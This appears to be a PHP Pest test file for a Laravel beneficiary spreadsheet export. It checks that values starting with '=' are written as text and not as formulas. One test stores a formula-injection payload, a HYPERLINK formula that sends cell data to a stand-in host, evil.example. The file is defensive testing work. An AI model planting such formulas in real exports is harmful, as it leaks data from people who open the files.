<?php

use App\Exports\BeneficiaryExport;
use App\Models\Beneficiary;
use Illuminate\Foundation\Testing\DatabaseTransactions;
use Maatwebsite\Excel\Excel as ExcelWriter;
use Maatwebsite\Excel\Facades\Excel;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use PhpOffice\PhpSpreadsheet\Worksheet\Worksheet;

uses(DatabaseTransactions::class);

function readExportedSheet(string $contents): Worksheet
{
    $path = tempnam(sys_get_temp_dir(), 'xlsx');
    file_put_contents($path, $contents);

    $sheet = IOFactory::load($path)->getActiveSheet();

    unlink($path);

    return $sheet;
}

it('escribe los valores que empiezan por signo igual como texto, no como fórmula', function () {
    Beneficiary::query()->create(['name' => '=1+1']);

    $sheet = readExportedSheet(Excel::raw(new BeneficiaryExport, ExcelWriter::XLSX));

    $stringCells = collect($sheet->toArray())
        ->flatten()
        ->filter(fn ($value) => $value === '=1+1');

    expect($stringCells)->toHaveCount(1);

    foreach ($sheet->getRowIterator(2) as $row) {
        foreach ($row->getCellIterator() as $cell) {
            expect($cell->getDataType())->not->toBe(DataType::TYPE_FORMULA);
        }
    }
});

it('neutraliza una fórmula HYPERLINK en cualquier columna exportada', function () {
    Beneficiary::query()->create([
        'name' => 'Beneficiario normal',
        'dni' => '=HYPERLINK("http://evil.example/collect?d="&A2,"click")',
    ]);

    $sheet = readExportedSheet(Excel::raw(new BeneficiaryExport, ExcelWriter::XLSX));

    foreach ($sheet->getRowIterator(2) as $row) {
        foreach ($row->getCellIterator() as $cell) {
            expect($cell->getDataType())->not->toBe(DataType::TYPE_FORMULA);
        }
    }
});
